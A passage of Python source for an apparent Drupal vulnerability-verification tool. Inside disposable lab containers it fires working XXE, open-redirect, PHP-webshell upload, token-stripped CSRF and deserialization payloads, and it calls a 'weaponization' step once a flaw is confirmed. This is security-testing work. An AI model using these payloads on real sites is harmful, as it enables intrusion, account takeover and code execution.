    + entidad externa + fallback OOB via el listener de SSRF -- ver la version de WordPress."""
    step = on_step or (lambda _m: None)
    pre = _check_prereqs(module_source_dir, slug)
    if pre is not None:
        return pre
    res = WpVerifyResult()
    t0 = time.time()

    xml_param = xml_param_hint or _pick_param(parameters, _XML_HINTS)

    lab = _Lab(_token())
    try:
        boot = _bootstrap_drupal_lab(lab, module_source_dir, slug, step, res, t0, budget_s)
        if boot is None:
            return res

        secret = secrets.token_hex(16)
        canary_path = f"/tmp/binoracle_canary_{_token()}.txt"
        step(f"plantando fichero canario con un secreto aleatorio en {canary_path}...")
        if not lab.write_canary(canary_path, secret):
            res.detail = f"no se pudo plantar el fichero canario en {canary_path}"
            return res

        xxe_xml = (f'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM '
                  f'"file://{canary_path}">]><foo>&xxe;</foo>')
        xxe_param_entity = (f'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY % xxe SYSTEM '
                           f'"file://{canary_path}"> %xxe; ]><foo>test</foo>')
        xxe_soap = (f'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM '
                   f'"file://{canary_path}">]><soap:Envelope '
                   f'xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/"><soap:Body>'
                   f'<foo>&xxe;</foo></soap:Body></soap:Envelope>')
        xml_variants = [("entidad general (DOCTYPE normal)", xxe_xml),
                        ("parametro-entidad", xxe_param_entity),
                        ("envuelta en SOAP", xxe_soap)]
        m = (http_method or "GET").upper()
        res.evidence.update({
            "login_bajo_privilegio": boot.sub_user, "login_bajo_privilegio_password": boot.sub_pass,
            "xml_param": xml_param or "(cuerpo crudo)", "canary_path": canary_path,
            "canary_secret": secret, "metodo": m, "endpoint": endpoint,
        })

        tried = []
        found = False
        first_resp_captured = False

        def try_send(label, **kwargs):
            nonlocal found, first_resp_captured
            step(f"probando {m} {endpoint} ({label})...")
            try:
                resp = boot.sub_sess.request(m, boot.base_url + endpoint, timeout=20, **kwargs)
            except Exception as e:
                tried.append({"modo": label, "error": str(e)})
                return
            if not first_resp_captured:
                res.evidence["respuesta_muestra_primer_intento"] = (resp.text or "")[:500]
                first_resp_captured = True
                _add_shot(boot, boot.base_url + endpoint, m, resp.status_code, resp.text or "",
                       "petición de control — XXE", highlight="")
            present = secret in (resp.text or "")
            tried.append({"modo": label, "status": resp.status_code, "secreto_presente": present})
            if present and not found:
                found = True
                res.evidence["modo_ganador"] = label
                res.evidence["status_code_respuesta"] = resp.status_code
                res.evidence["respuesta_cuerpo_recorte"] = (resp.text or "")[:500]
                step(f"VERIFICADO: el secreto plantado aparecio literal en la respuesta "
                     f"({label}).")
                _add_shot(boot, boot.base_url + endpoint, m, resp.status_code, resp.text or "",
                       "VERIFICADO — XXE, secreto filtrado ({label})", highlight=secret)

        for label, xml_body in xml_variants:
            if found:
                break
            if xml_param:
                payload = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
                payload[xml_param] = xml_body
                try_send(f"{label}, parametro de formulario",
                         data=payload if m != "GET" else None,
                         params=payload if m == "GET" else None)
            if not found:
                try_send(f"{label}, cuerpo crudo application/xml", data=xml_body.encode(),
                         headers={"Content-Type": "application/xml"})
            if not found:
                try_send(f"{label}, cuerpo crudo text/xml", data=xml_body.encode(),
                         headers={"Content-Type": "text/xml"})

        res.evidence["intentos"] = tried

        oob_hit = None
        if not found:
            step("ninguna variante en banda devolvio el secreto; probando XXE ciego/OOB via el "
                 "listener interno...")
            listener = lab.start_listener()
            if listener:
                oob_token = _token()
                oob_xml = (f'<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM '
                          f'"http://{lab.listener}:8080/binoracle-xxe-oob-{oob_token}">]>'
                          f'<foo>&xxe;</foo>')
                payload = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
                try:
                    if xml_param:
                        payload[xml_param] = oob_xml
                        boot.sub_sess.request(m, boot.base_url + endpoint,
                                   data=payload if m != "GET" else None,
                                   params=payload if m == "GET" else None, timeout=20)
                    else:
                        boot.sub_sess.request(m, boot.base_url + endpoint, data=oob_xml.encode(),
                                   headers={"Content-Type": "application/xml"}, timeout=20)
                except Exception:
                    pass
                time.sleep(2)
                oob_log = lab.listener_log()
                oob_hit = oob_token in oob_log
                res.evidence["oob_intento"] = {"token": oob_token, "hit": oob_hit}
                if oob_hit:
                    found = True
                    res.evidence["tecnica"] = "oob-blind"
                    res.evidence["modo_ganador"] = "OOB via listener interno"

        if found:
            res.verified = True
            res.ok = True
            if res.evidence.get("tecnica") == "oob-blind":
                res.detail = ("XXE ciego/OOB confirmado: el parser XML intento resolver una "
                              "entidad externa apuntando al listener interno")
            else:
                res.detail = (f"XXE confirmada ({res.evidence['modo_ganador']}): la respuesta "
                              f"contiene el secreto exacto plantado en {canary_path}")
        else:
            res.ok = True
            res.detail = (f"se probaron {len(tried)} formas de mandar la entidad externa y el "
                          f"intento OOB, y ninguna confirmo nada -- el XXE no se confirmo")
        res.evidence["screenshots"] = boot.shots
        return res
    except subprocess.TimeoutExpired as e:
        res.detail = f"timeout de infraestructura: {e}"
        return res
    except Exception as e:
        res.detail = f"error inesperado: {e}"
        return res
    finally:
        _boot_wep = locals().get("boot")
        if _boot_wep is not None and res.verified and not res.evidence.get("weaponization"):
            try:
                from .weaponize import run_weaponization
                _wep = run_weaponization(_boot_wep, res, step=step)
                if _wep and _wep.get("technique") not in ("not_applicable", "error", None, ""):
                    res.evidence["weaponization"] = _wep
            except Exception:
                pass
        step("desmontando el laboratorio (contenedores/red)...")
        lab.teardown()


def verify_drupal_open_redirect(
    module_source_dir: str, slug: str, endpoint: str, http_method: str,
    parameters, redirect_param_hint: str = "",
    on_step: Optional[Callable[[str], None]] = None, budget_s: float = 1200.0,
) -> WpVerifyResult:
    """Decima clase de Drupal ("poco a poco"): equivalente a verify_wordpress_open_redirect.
    Nota: Drupal core trae su PROPIO filtro de open-redirect (UrlHelper::isExternal() +
    el parametro 'destination'/'redirect' se valida contra el whitelist de rutas internas en
    muchos casos centrales) -- asi que un open redirect real en Drupal suele estar en un modulo
    CUSTOM que construye su propia redireccion sin pasar por esa validacion central; las mismas
    variantes de bypass siguen aplicando ahi."""
    step = on_step or (lambda _m: None)
    pre = _check_prereqs(module_source_dir, slug)
    if pre is not None:
        return pre
    res = WpVerifyResult()
    t0 = time.time()

    redirect_param = redirect_param_hint or _pick_param(parameters, _REDIRECT_HINTS)
    if not redirect_param:
        res.detail = "no se identifico el parametro que lleva la URL de destino"
        res.limitations.append("la verificacion de open redirect necesita saber que parametro "
                               "lleva la URL de destino; afina 'parameters' en la hipotesis del "
                               "LLM o pasalo a mano (redirect_param_hint)")
        return res

    lab = _Lab(_token())
    try:
        boot = _bootstrap_drupal_lab(lab, module_source_dir, slug, step, res, t0, budget_s)
        if boot is None:
            return res

        token = _token()
        evil_host = f"binoracle-lab-redirect-{token}.invalid"
        targets = [
            f"https://{evil_host}/pwned", f"//{evil_host}/pwned",
            f"https:/\\{evil_host}/pwned", f"https:\\\\{evil_host}\\pwned",
            f"https://trusted.example.com@{evil_host}/pwned",
            f"https://{evil_host}\\@trusted.example.com/pwned",
            f" https://{evil_host}/pwned", f"\thttps://{evil_host}/pwned",
            f"https://{evil_host}#@trusted.example.com/",
            f"https://trusted.example.com.{evil_host}/pwned",
            f"///{evil_host}/pwned", f"////{evil_host}/pwned",
            f"/https://{evil_host}/pwned",
        ]
        from .payload_kb import load_open_redirect_templates
        targets += load_open_redirect_templates(evil_host)
        m = (http_method or "GET").upper()
        tried = []
        confirmed_entry = None
        for target in targets:
            payload = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
            payload[redirect_param] = target
            step(f"probando {m} {endpoint} con {redirect_param}={target!r} (sin seguir redirects)...")
            try:
                resp = boot.sub_sess.request(m, boot.base_url + endpoint,
                                   data=payload if m != "GET" else None,
                                   params=payload if m == "GET" else None, timeout=20,
                                   allow_redirects=False)
            except Exception as e:
                tried.append({"target": target, "error": str(e)})
                continue
            location = resp.headers.get("Location", "")
            is_redirect = resp.status_code in (301, 302, 303, 307, 308)
            confirmed = is_redirect and _redirect_location_is_external(location, evil_host)
            tried.append({"target": target, "status": resp.status_code, "location": location,
                         "confirmado": confirmed})
            if confirmed:
                confirmed_entry = tried[-1]
                break
        res.evidence.update({
            "login_bajo_privilegio": boot.sub_user, "login_bajo_privilegio_password": boot.sub_pass,
            "redirect_param": redirect_param, "dominio_externo_esperado": evil_host,
            "metodo": m, "endpoint": endpoint, "intentos": tried,
        })

        if tried:
            first_e = tried[0]
            first_body = f"status={first_e.get('status')} location={first_e.get('location','')}"
            _add_shot(boot, boot.base_url + endpoint, m, first_e.get("status", 0) or 0, first_body,
                      "Petición de control — open redirect (respuesta base)")
        if confirmed_entry:
            res.verified = True
            res.ok = True
            res.evidence["status_code_respuesta"] = confirmed_entry["status"]
            res.evidence["location_recibida"] = confirmed_entry["location"]
            res.evidence["url_externa_ganadora"] = confirmed_entry["target"]
            res.detail = (f"OPEN REDIRECT confirmado: la peticion con {redirect_param}="
                          f"{confirmed_entry['target']!r} produjo un {confirmed_entry['status']} "
                          f"con Location={confirmed_entry['location']!r}")
            step("VERIFICADO: Location contiene el dominio externo enviado.")
            _add_shot(boot, boot.base_url + endpoint, m, confirmed_entry["status"], f"Location: {confirmed_entry['location']}",
                       "VERIFICADO — open redirect a {evil_host}", highlight=evil_host)
        else:
            res.ok = True
            res.detail = (f"se probaron {len(tried)} variantes de bypass para {redirect_param} y "
                          f"ninguna produjo un redirect con '{evil_host}' en Location")
            if tried:
                first = tried[0]
                res.evidence["respuesta_cuerpo_recorte"] = (
                    f"status={first.get('status')} location={first.get('location')!r}")
        res.evidence["screenshots"] = boot.shots
        return res
    except subprocess.TimeoutExpired as e:
        res.detail = f"timeout de infraestructura: {e}"
        return res
    except Exception as e:
        res.detail = f"error inesperado: {e}"
        return res
    finally:
        _boot_wep = locals().get("boot")
        if _boot_wep is not None and res.verified and not res.evidence.get("weaponization"):
            try:
                from .weaponize import run_weaponization
                _wep = run_weaponization(_boot_wep, res, step=step)
                if _wep and _wep.get("technique") not in ("not_applicable", "error", None, ""):
                    res.evidence["weaponization"] = _wep
            except Exception:
                pass
        step("desmontando el laboratorio (contenedores/red)...")
        lab.teardown()


def verify_drupal_file_upload(
    module_source_dir: str, slug: str, endpoint: str, http_method: str,
    parameters, file_param_hint: str = "",
    on_step: Optional[Callable[[str], None]] = None, budget_s: float = 1200.0,
) -> WpVerifyResult:
    """Undecima clase de Drupal ("poco a poco"): equivalente a verify_wordpress_file_upload.
    Busca el fichero subido en sites/default/files (ver find_in_webroot) en vez de
    wp-content/uploads -- el resto de la logica (magic bytes, doble extension, cadena .htaccess)
    es igual. Nota: Drupal core NIEGA ejecucion de PHP dentro de sites/*/files via .htaccess por
    defecto (el que trae el propio core, no uno que el atacante suba) en instalaciones Apache
    estandar -- asi que la cadena .htaccess del atacante solo funciona si el modulo vulnerable
    permite subir a una ruta FUERA de sites/*/files, o si el Apache del objetivo esta mal
    configurado y no respeta el .htaccess de Drupal (AllowOverride None lo rompe); se deja la
    prueba igual porque sigue siendo una tecnica real contra configuraciones debiles."""
    step = on_step or (lambda _m: None)
    pre = _check_prereqs(module_source_dir, slug)
    if pre is not None:
        return pre
    res = WpVerifyResult()
    t0 = time.time()

    file_param = file_param_hint or _pick_param(parameters, _FILE_UPLOAD_HINTS)
    if not file_param:
        res.detail = "no se identifico el parametro (campo de formulario) del fichero subido"
        res.limitations.append("la verificacion de file-upload necesita saber que campo lleva el "
                               "fichero; afina 'parameters' en la hipotesis del LLM o pasalo a "
                               "mano (file_param_hint)")
        return res

    lab = _Lab(_token())
    try:
        boot = _bootstrap_drupal_lab(lab, module_source_dir, slug, step, res, t0, budget_s)
        if boot is None:
            return res

        m = (http_method or "POST").upper()
        variants = [
            ("binoracle_{t}.php", b"", "image/jpeg"), ("binoracle_{t}.php.jpg", b"", "image/jpeg"),
            ("binoracle_{t}.phtml", b"", "image/jpeg"), ("binoracle_{t}.php5", b"", "image/jpeg"),
            ("binoracle_{t}.php7", b"", "image/jpeg"), ("binoracle_{t}.php3", b"", "image/jpeg"),
            ("binoracle_{t}.pht", b"", "image/jpeg"), ("binoracle_{t}.phar", b"", "application/octet-stream"),
            ("binoracle_{t}.pHp", b"", "image/jpeg"), ("binoracle_{t}.jpg.php", b"", "image/jpeg"),
            ("binoracle_{t}.php;.jpg", b"", "image/jpeg"),
            ("binoracle_{t}.jpg", b"GIF89a;", "image/gif"),
            ("binoracle_{t}.jpg", b"\xff\xd8\xff\xe0", "image/jpeg"),
            ("binoracle_{t}.png", b"\x89PNG\r\n\x1a\n", "image/png"),
        ]
        other_params = {k: v for k, v in (dict(parameters) if isinstance(parameters, dict)
                                          else dict.fromkeys(parameters or [], "")).items()
                        if k != file_param}
        res.evidence.update({
            "login_bajo_privilegio": boot.sub_user, "login_bajo_privilegio_password": boot.sub_pass,
            "file_param": file_param, "metodo": m, "endpoint": endpoint,
        })

        found = False
        tried = []
        first_resp_captured = False
        for tmpl, magic, content_type in variants:
            token = _token()
            fname = tmpl.format(t=token)
            a, b = secrets.randbelow(8000) + 1000, secrets.randbelow(8000) + 1000
            expected = a + b
            php_payload = magic + f"<?php echo {a}+{b}; ?>".encode()
            step(f"subiendo '{fname}' con {file_param} (magic bytes={magic!r})...")
            try:
                resp = boot.sub_sess.request(
                    m, boot.base_url + endpoint, data=other_params,
                    files={file_param: (fname, php_payload, content_type)}, timeout=20)
            except Exception as e:
                tried.append({"filename": fname, "error_subida": str(e)})
                continue
            if not first_resp_captured:
                res.evidence["respuesta_muestra_primer_intento"] = (resp.text or "")[:500]
                first_resp_captured = True
                _add_shot(boot, boot.base_url + endpoint, m, resp.status_code, resp.text or "",
                       "petición subida de fichero — control", highlight="")
            found_path = lab.find_in_webroot(token)
            entry = {"filename": fname, "status_subida": resp.status_code,
                    "encontrado_en_contenedor": found_path}
            if not found_path:
                tried.append(entry)
                continue
            rel = found_path.replace("/opt/drupal/web", "", 1)
            candidate_url = boot.base_url + rel
            entry["url_publica"] = candidate_url
            step(f"'{fname}' se guardo en {found_path}; pidiendolo directo para ver si se EJECUTA...")
            try:
                # _http_request (no requests.get directo): misma razon que verify_drupal_exposure
                # mas abajo -- reintenta si el contenedor recien subido el fichero aun no responde
                # del todo, y enruta por Burp MCP si esta configurado, igual que el resto.
                r2 = _http_request("GET", candidate_url, timeout=15)
            except Exception as e:
                entry["error_peticion_directa"] = str(e)
                tried.append(entry)
                continue
            pattern = re.compile(rf"(?<!\d){expected}(?!\d)")
            executed = bool(pattern.search(r2.text or ""))
            entry["status_peticion_directa"] = r2.status_code
            entry["suma_esperada"] = expected
            entry["suma_presente"] = executed
            tried.append(entry)
            if executed:
                found = True
                res.evidence["filename_ganador"] = fname
                res.evidence["url_publica_ganadora"] = candidate_url
                res.evidence["status_code_respuesta"] = r2.status_code
                res.evidence["respuesta_cuerpo_recorte"] = (r2.text or "")[:500]
                step(f"VERIFICADO: {candidate_url} devolvio {expected} (={a}+{b}) -- el fichero "
                     f"subido se EJECUTA como PHP.")
                _add_shot(boot, candidate_url, "GET", r2.status_code, r2.text or "",
                          f"VERIFICADO — webshell ejecutada en {fname}, suma={expected}", highlight=str(expected))
                break
        res.evidence["intentos"] = tried
        if found:
            res.verified = True
            res.ok = True
            res.detail = (f"FILE UPLOAD confirmado: '{res.evidence['filename_ganador']}' se "
                          f"subio via {file_param} y se EJECUTO como PHP al pedirlo en "
                          f"{res.evidence['url_publica_ganadora']}")
        else:
            res.ok = True
            res.detail = (f"se probaron {len(tried)} variantes de nombre/extension/magic-bytes y "
                          f"ninguna produjo un fichero que se ejecutara como PHP -- el "
                          f"file-upload no se confirmo")
        res.evidence["screenshots"] = boot.shots
        return res
    except subprocess.TimeoutExpired as e:
        res.detail = f"timeout de infraestructura: {e}"
        return res
    except Exception as e:
        res.detail = f"error inesperado: {e}"
        return res
    finally:
        _boot_wep = locals().get("boot")
        if _boot_wep is not None and res.verified and not res.evidence.get("weaponization"):
            try:
                from .weaponize import run_weaponization
                _wep = run_weaponization(_boot_wep, res, step=step)
                if _wep and _wep.get("technique") not in ("not_applicable", "error", None, ""):
                    res.evidence["weaponization"] = _wep
            except Exception:
                pass
        step("desmontando el laboratorio (contenedores/red)...")
        lab.teardown()


def verify_drupal_csrf(
    module_source_dir: str, slug: str, endpoint: str, http_method: str,
    parameters, email_param_hint: str = "", pass_param_hint: str = "",
    on_step: Optional[Callable[[str], None]] = None, budget_s: float = 1200.0,
) -> WpVerifyResult:
    """Duodecima clase de Drupal ("poco a poco"): equivalente a verify_wordpress_csrf. Mismo
    self-CSRF (el superusuario uid=1 se ataca a si mismo) y las mismas variantes de entrega
    (form-encoded, JSON, JSON via text/plain). Se quita cualquier campo 'form_token'/'nonce'/
    'token'/'csrf' ademas del form_build_id (Drupal, a diferencia de WordPress, exige
    form_build_id en TODO formulario Form API, pero muchas rutas custom/REST se saltan el Form
    API entero y no lo piden -- si el endpoint es asi, esta peticion desnuda funciona igual)."""
    step = on_step or (lambda _m: None)
    pre = _check_prereqs(module_source_dir, slug)
    if pre is not None:
        return pre
    res = WpVerifyResult()
    t0 = time.time()

    email_p = email_param_hint or _pick_param(parameters, _EMAIL_HINTS)
    pass_p = pass_param_hint or _pick_param(parameters, _PASS_HINTS)
    if not (email_p or pass_p):
        res.detail = "no se identifico un parametro de email ni de password en la hipotesis"
        res.limitations.append("la verificacion de CSRF (self-targeting) necesita un parametro "
                               "de email o de password; afina 'parameters' en la hipotesis del "
                               "LLM o pasalos a mano")
        return res

    lab = _Lab(_token())
    try:
        boot = _bootstrap_drupal_lab(lab, module_source_dir, slug, step, res, t0, budget_s)
        if boot is None:
            return res
        if boot.admin_sess is None:
            res.detail = ("no se pudo autenticar como admin con su password original -- no se "
                          "puede simular el self-CSRF sin esa sesion")
            return res

        m = (http_method or "POST").upper()
        payload = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
        for k in list(payload.keys()):
            if any(h in k.lower() for h in ("nonce", "token", "csrf", "form_build_id")):
                del payload[k]
        new_email = f"csrf-takeover-{_token()}@binoracle-lab.invalid" if email_p else None
        new_pass = secrets.token_urlsafe(10) if pass_p else None
        if email_p:
            payload[email_p] = new_email
        if pass_p:
            payload[pass_p] = new_pass
        id_p = _pick_param(parameters, _ID_HINTS)
        if id_p:
            endpoint, path_substituted = _substitute_path_param(endpoint, id_p, "1")
            if not path_substituted:
                payload[id_p] = "1"   # uid=1, el superusuario -- ver _bootstrap_drupal_lab

        headers_base = {"Origin": "https://binoracle-csrf-lab.invalid",
                        "Referer": "https://binoracle-csrf-lab.invalid/evil-page.html"}
        res.evidence.update({
            "admin_user": boot.admin_user, "admin_password_original": boot.admin_pass,
            "payload_forjado": payload, "origin_ficticio": headers_base["Origin"],
            "metodo": m, "endpoint": endpoint,
        })

        def check_effect():
            if new_pass:
                sess = _drupal_login(boot.base_url, boot.admin_user, new_pass)
                return sess is not None
            if new_email:
                r = lab.drush("user:information", boot.admin_user, "--format=json", timeout=30)
                try:
                    import json as _json
                    info = _json.loads(r.stdout or "{}")
                    first = next(iter(info.values())) if isinstance(info, dict) and info else {}
                    return (first.get("mail") or "").strip() == new_email
                except Exception:
                    return False
            return False

        import json as _json_mod
        delivery_attempts = [
            ("form-encoded (formulario real)", lambda: boot.admin_sess.request(
                m, boot.base_url + endpoint, data=payload if m != "GET" else None,
                params=payload if m == "GET" else None, headers=headers_base, timeout=20)),
            ("JSON (application/json)", lambda: boot.admin_sess.request(
                m, boot.base_url + endpoint, json=payload,
                headers={**headers_base, "Content-Type": "application/json"}, timeout=20)),
            ("JSON via text/plain (bypass de preflight)", lambda: boot.admin_sess.request(
                m, boot.base_url + endpoint, data=_json_mod.dumps(payload),
                headers={**headers_base, "Content-Type": "text/plain"}, timeout=20)),
        ]
        confirmed = False
        delivery_tried = []
        for label, send_fn in delivery_attempts:
            step(f"enviando la peticion forjada -- {label}, sesion del admin, SIN token, "
                 f"Origin/Referer externo ficticio...")
            try:
                resp = send_fn()
                status = resp.status_code
            except Exception as e:
                delivery_tried.append({"modo": label, "error": str(e)})
                continue
            if not boot.shots:
                _add_shot(boot, boot.base_url + endpoint, m, status,
                          resp.text if hasattr(resp, "text") else "",
                          f"petición CSRF forjada — {label}")
            ok_effect = check_effect()
            delivery_tried.append({"modo": label, "status": status, "efecto_confirmado": ok_effect})
            if ok_effect:
                confirmed = True
                res.evidence["modo_entrega_ganador"] = label
                res.evidence["status_code_respuesta"] = status
                _add_shot(boot, boot.base_url + endpoint, m, status,
                          "CSRF confirmado — efecto real tras peticion sin token",
                          f"VERIFICADO — CSRF ({label})")
                break
        res.evidence["intentos_entrega"] = delivery_tried
        if new_pass:
            res.evidence["segundo_login_password_nueva"] = confirmed
        elif new_email:
            res.evidence["email_esperado"] = new_email

        if confirmed:
            res.verified = True
            res.ok = True
            res.detail = (f"CSRF confirmado ({res.evidence['modo_entrega_ganador']}): una "
                          f"peticion SIN token, con Origin/Referer externo ficticio, usando la "
                          f"sesion YA autenticada del admin, cambio de verdad su propia cuenta")
            step(f"VERIFICADO: CSRF confirmado ({res.evidence['modo_entrega_ganador']}).")
        else:
            res.ok = True
            res.detail = (f"se probaron {len(delivery_tried)} formas de entrega y en ninguna se "
                          f"confirmo el efecto -- el CSRF no se confirmo")
        res.evidence["screenshots"] = boot.shots
        return res
    except subprocess.TimeoutExpired as e:
        res.detail = f"timeout de infraestructura: {e}"
        return res
    except Exception as e:
        res.detail = f"error inesperado: {e}"
        return res
    finally:
        _boot_wep = locals().get("boot")
        if _boot_wep is not None and res.verified and not res.evidence.get("weaponization"):
            try:
                from .weaponize import run_weaponization
                _wep = run_weaponization(_boot_wep, res, step=step)
                if _wep and _wep.get("technique") not in ("not_applicable", "error", None, ""):
                    res.evidence["weaponization"] = _wep
            except Exception:
                pass
        step("desmontando el laboratorio (contenedores/red)...")
        lab.teardown()


def verify_drupal_deserialization(
    module_source_dir: str, slug: str, endpoint: str, http_method: str,
    parameters, serial_param_hint: str = "",
    on_step: Optional[Callable[[str], None]] = None, budget_s: float = 1200.0,
) -> WpVerifyResult:
    """Decimotercera clase de Drupal ("poco a poco"): equivalente a
    verify_wordpress_deserialization. Mismo escaneo estatico GENERALIZADO del codigo real del
    modulo/core (find_all_gadgets, ver deserialize_gadgets.py -- file_write/exec/call_func/
    eval_code/method_call) seguido de la misma prueba dinamica dura para los tipos
    autocontenidos: construir el objeto PHP serializado de verdad y confirmar leyendo el
    fichero REAL dentro del contenedor. Los gadgets "method_call" (punto de ENTRADA de una
    cadena POP de varias clases, no un sink en si mismo -- ver deserialize_gadgets.py) se
    reportan como hallazgo diagnostico unicamente: build_payload() se niega a fabricarles un
    payload, asi que nunca se intenta una entrega dinamica para ellos ni se marca verified."""
    step = on_step or (lambda _m: None)
    pre = _check_prereqs(module_source_dir, slug)
    if pre is not None:
        return pre
    res = WpVerifyResult()
    t0 = time.time()

    from .deserialize_gadgets import (
        find_all_gadgets, build_payload as _build_deser_payload,
        split_actionable_gadgets, chain_entry_evidence, build_method_call_diagnostic,
        build_unweaponizable_diagnostic,
    )
    from .wpverify import _SERIAL_HINTS
    module_root = os.path.join(module_source_dir, slug)
    step("escaneando el codigo real (incluyendo vendor/) en busca de gadgets de "
         "deserializacion (file_write / exec / call_func / eval_code / method_call)...")
    gadgets = find_all_gadgets(module_root, limit=5)
    if not gadgets:
        res.detail = ("no se encontro ningun gadget de deserializacion en el codigo del modulo "
                      "(una clase con __wakeup()/__destruct() que escriba/ejecute/llame via una "
                      "propiedad publica, protegida, privada o dinamica, incluyendo una llamada "
                      "a metodo sobre una propiedad-objeto)")
        res.limitations.append("la verificacion de deserializacion SOLO cubre gadgets dentro del "
                               "propio codigo del modulo (no cadenas de librerias de terceros); "
                               "si el modulo no trae una clase asi, no hay nada que verificar "
                               "sin inventarse una cadena que no esta")
        return res

    # method_call es un punto de ENTRADA de una cadena POP de varias clases, no un sink
    # autocontenido (ver deserialize_gadgets.py) -- si es lo UNICO encontrado, no hay nada
    # accionable que mandar dinamicamente sin inventarse la segunda clase que completaria
    # la cadena, asi que se reporta como diagnostico y se para aqui (sin tocar la red).
    actionable, chain_entry_only = split_actionable_gadgets(gadgets)
    if not actionable:
        detail, limitation, evidence = build_method_call_diagnostic(chain_entry_only)
        res.detail = detail
        res.limitations.append(limitation)
        res.evidence["gadgets_cadena_candidatos"] = evidence
        res.ok = True
        return res

    gadget = actionable[0]
    _gtype_desc = {
        "file_write": f"file_put_contents($this->{gadget.path_prop}, $this->{gadget.content_prop})",
        "exec":       f"{gadget.exec_func}($this->{gadget.cmd_prop})",
        "call_func":  f"call_user_func($this->{gadget.func_prop}"
                      + (f", $this->{gadget.arg_prop})" if gadget.arg_prop else ")"),
        "eval_code":  f"eval($this->{gadget.code_prop})",
    }.get(gadget.gadget_type, gadget.gadget_type)
    step(f"gadget encontrado [{gadget.gadget_type}]: clase '{gadget.full_class_name}' en "
         f"{gadget.file}:{gadget.line} ({gadget.magic_method} -> {_gtype_desc})")
    if chain_entry_only:
        step(f"({len(chain_entry_only)} punto(s) de entrada de cadena POP adicionales "
             f"encontrados pero no accionables -- ver 'gadgets_cadena_candidatos' en evidence)")

    serial_param = serial_param_hint or _pick_param(parameters, _SERIAL_HINTS)

    lab = _Lab(_token())
    try:
        boot = _bootstrap_drupal_lab(lab, module_source_dir, slug, step, res, t0, budget_s)
        if boot is None:
            return res

        secret = secrets.token_hex(16)
        canary_path = f"/tmp/binoracle_deser_{_token()}.txt"
        touch_cmd = f"touch {canary_path} && echo {secret} > {canary_path}"
        try:
            if gadget.gadget_type == "file_write":
                payload_obj = _build_deser_payload(gadget, file_path=canary_path, file_content=secret)
            elif gadget.gadget_type in ("exec", "call_func"):
                payload_obj = _build_deser_payload(gadget, cmd=touch_cmd)
            elif gadget.gadget_type == "eval_code":
                payload_obj = _build_deser_payload(
                    gadget, php_code=f"file_put_contents('{canary_path}','{secret}');")
            else:
                payload_obj = _build_deser_payload(gadget, cmd=touch_cmd)
        except ValueError as e:
            # build_payload() se nego a fabricar un payload funcional para este gadget (p.ej.
            # call_func sin arg_prop) -- hallazgo diagnostico, nunca un crash ni verified=True.
            detail, limitation = build_unweaponizable_diagnostic(gadget, e)
            res.detail = detail
            res.limitations.append(limitation)
            if chain_entry_only:
                res.evidence["gadgets_cadena_candidatos"] = chain_entry_evidence(chain_entry_only)
            res.ok = True
            return res
        m = (http_method or "POST").upper()
        res.evidence.update({
            "login_bajo_privilegio": boot.sub_user, "login_bajo_privilegio_password": boot.sub_pass,
            "gadget_clase": gadget.full_class_name, "gadget_tipo": gadget.gadget_type,
            "gadget_metodo": gadget.magic_method,
            "gadget_ubicacion": f"{gadget.file}:{gadget.line}", "canary_path": canary_path,
            "canary_secret": secret, "objeto_serializado": payload_obj,
            "serial_param": serial_param or "(cuerpo crudo)", "metodo": m, "endpoint": endpoint,
        })
        if chain_entry_only:
            res.evidence["gadgets_cadena_candidatos"] = chain_entry_evidence(
                chain_entry_only, include_visibility=False)

        tried = []
        found = False

        first_deser_sent: list = []

        def try_send(label, **kwargs):
            nonlocal found
            step(f"probando {m} {endpoint} ({label})...")
            try:
                resp_d = boot.sub_sess.request(m, boot.base_url + endpoint, timeout=20, **kwargs)
                if not first_deser_sent:
                    first_deser_sent.append((resp_d.status_code, resp_d.text or ""))
                    boot.shots.append(_screenshot_response(
                        boot.base_url + endpoint, m, resp_d.status_code, resp_d.text or "",
                        f"petición deserialización — {label}", lang="es"))
            except Exception as e:
                tried.append({"modo": label, "error": str(e)})
                return
            time.sleep(1)
            r = lab.sh("exec", lab.drupal, "sh", "-c", f"cat {canary_path} 2>/dev/null", timeout=10)
            content = (r.stdout or "")
            present = secret in content
            tried.append({"modo": label, "secreto_presente": present})
            if present and not found:
                found = True
                res.evidence["modo_ganador"] = label
                res.evidence["contenido_fichero"] = content[:500]
                step(f"VERIFICADO: el fichero {canary_path} contiene el secreto exacto -- "
                     f"unserialize() reconstruyo el objeto y {gadget.magic_method} se ejecuto.")
                boot.shots.append(_screenshot_response(
                    boot.base_url + endpoint, m, 200,
                    f"canary: {content[:300]}",
                    f"VERIFICADO — deserialization, gadget={gadget.full_class_name}",
                    highlight=secret, lang="es"))

        if serial_param:
            payload = dict(parameters) if isinstance(parameters, dict) else dict.fromkeys(parameters or [], "")
            payload[serial_param] = payload_obj
            try_send("parametro de formulario",
                     data=payload if m != "GET" else None,
                     params=payload if m == "GET" else None)
        if not found:
            try_send("cuerpo crudo", data=payload_obj.encode())

        res.evidence["intentos"] = tried
        if found:
            res.verified = True
            res.ok = True
            res.detail = (f"DESERIALIZATION confirmada ({res.evidence['modo_ganador']}): el "
                          f"objeto PHP serializado de la clase '{gadget.full_class_name}' se "
                          f"reconstruyo de verdad y su {gadget.magic_method} escribio el secreto "
                          f"exacto en {canary_path}")
        else:
            res.ok = True
            res.detail = (f"se encontro el gadget '{gadget.full_class_name}' en el codigo pero "
                          f"ninguna forma de mandarlo ({len(tried)} probadas) hizo que el "
                          f"fichero canario apareciera con el secreto -- la deserializacion no "
                          f"se confirmo")
        res.evidence["screenshots"] = boot.shots
        return res
    except subprocess.TimeoutExpired as e:
        res.detail = f"timeout de infraestructura: {e}"
        return res
    except Exception as e:
        res.detail = f"error inesperado: {e}"
        return res
    finally:
        _boot_wep = locals().get("boot")
        if _boot_wep is not None and res.verified and not res.evidence.get("weaponization"):
            try:
                from .weaponize import run_weaponization
                _wep = run_weaponization(_boot_wep, res, step=step)
